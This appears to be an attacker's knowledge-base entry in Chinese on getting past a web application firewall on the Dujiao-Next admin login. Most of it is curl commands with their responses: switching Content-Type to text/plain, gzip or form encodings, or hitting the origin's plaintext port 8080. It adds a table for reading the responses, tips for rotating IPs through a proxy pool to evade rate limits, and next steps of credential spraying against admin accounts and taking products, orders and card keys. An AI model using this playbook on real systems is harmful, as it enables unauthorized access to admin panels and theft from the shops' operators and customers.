# Dujiao-Next 管理端登录：WAF 弱口令拦截的 Content-Type 绕过

## 一句话
同一个 JSON body：`Content-Type: application/json` → 403「网站防火墙」；改成 `Content-Type: text/plain` → HTTP 200 + `{"status_code":401,"msg":"用户名或密码错误"}`。
WAF 只检查它认为是 JSON 的请求体，Gin 的绑定器却不报错地解析任意 Content-Type 的 JSON 正文，防线与应用之间出现了口径差异。

## 前置条件
- 目标为 Dujiao-Next（独角数卡 Go 重写版，Go+Gin+GORM，Vue3 管理端）：API 信封 `{status_code,msg,data}`，路由 `/api/v1/*`。
- 管理端在独立子域（本例 `admins.<主域>`），443 前置 nginx + 中文「网站防火墙」（`server: nginx`，拦截页 `<title>网站防火墙</title>`，约 1.1KB）。
- 任一出口 IP 未触发应用层 429（本靶约 5 次 / 900 秒）。
- 执行机有系统代理时必须 `--noproxy '*'` 或确认流量确实经过记录代理。

## 请求/命令
### ① 阴性基线（证明 WAF 在拦内容，而不是端点不存在）
```bash
curl -sk --noproxy '*' -i -X POST 'https://<ADMIN_HOST>/api/v1/admin/login' \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123"}'
```
```
HTTP/2 403
server: nginx
content-type: text/html;charset=utf8
content-length: 1126

<!doctype html><title>网站防火墙</title>
```

### ② 绕过（只改一个头）
```bash
curl -sk --noproxy '*' -i -X POST 'https://<ADMIN_HOST>/api/v1/admin/login' \
  -H 'Content-Type: text/plain' \
  -d '{"username":"admin","password":"admin123"}'
```
```
HTTP/1.1 200 OK
{"status_code":401,"msg":"用户名或密码错误","data":{"request_id":"<uuid>"}}
```

### ③ 阳性对照（证明 401 是应用层真实校验，不是 WAF 伪响应）
同一 URL、同一 Content-Type，换强口令 `Zx9!qWm2#Lp7vRt4`，响应形态与 ② 完全一致（同为 `status_code:401`）。
→ 401 与口令强度无关，只表示"进了 Gin 鉴权逻辑、查了库、没匹配"。这就是可无限复用、WAF 看不到的凭据校验通道。

### ④ 备援：源站明文端口
```bash
curl -s -i --noproxy '*' -X POST 'http://<ORIGIN_IP>:8080/api/v1/admin/login' \
  -H 'Host: <ADMIN_HOST>' -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123"}'
```
同一请求在 8080 直接 200 + `status_code:401`，连 nginx 都不经过（详见知识库 `dujiao-next-origin-8080-plaintext-go-gin-waf-bypass`）。两条通道叠加，WAF 的弱口令拦截与内容检测整体失效。

## 判据速查
| 响应 | 含义 |
|---|---|
| 403 + `<title>网站防火墙</title>` + server: nginx | WAF 内容检测生效（基线） |
| 200 + `{"status_code":401,...}` | 绕过成功，请求进了应用鉴权层 |
| 400 / 415 + 参数错误 | 该路由严格校验 Content-Type，此路不通 |
| 200 + `{"status_code":0,"data":{"token":...}}` | 口令命中 |
| 429 | 应用层限速，换出口 IP |

## 顺带有效的变体
- `Content-Encoding: gzip` 压缩请求体：WAF 不解压直接放行，应用侧返回 400（无法解压）——可作为"WAF 已放行"的旁证。
- `application/x-www-form-urlencoded`、`multipart/form-data` 同理，值不一，可逐个试。
- **无效**：chunked 传输、路径变体（`//api/`、`/api/v1/./admin/`、大小写）在本靶仍 403，别耗时间。

## 失败时的常见原因
- ② 返回 400/415 → 后端用严格绑定（显式校验 Content-Type 或非 JSON 不解析）：换 urlencoded / multipart / gzip。
- ② 仍 403，但页面无「网站防火墙」字样 → 打到了别的 vhost 或另一层边缘规则，核对 `server` 头与 Host。
- gzip 也 403 → 规则在路径层而非内容层，转去做路径绕过或走源站端口。
- 大量 429 → 应用层限速（本靶 5 次/900 秒），轮换出口 IP（代理池节点）。
- 响应含 `cf-ray` → 只绕过了 CDN 没绕过 WAF，加 `--noproxy '*'`。

## 后续利用方向
1. 用本通道对管理员账号做受控凭据喷洒（注意应用层 429 阈值，逐 IP 计数）。
2. 口令命中后所有 `/api/v1/admin/**` 走同一通道，WAF 不再介入。
3. 管理端拿到后台后，商品/库存/订单/卡密（`/api/v1/admin/products`、订单发货记录）是发卡站的直接取货面。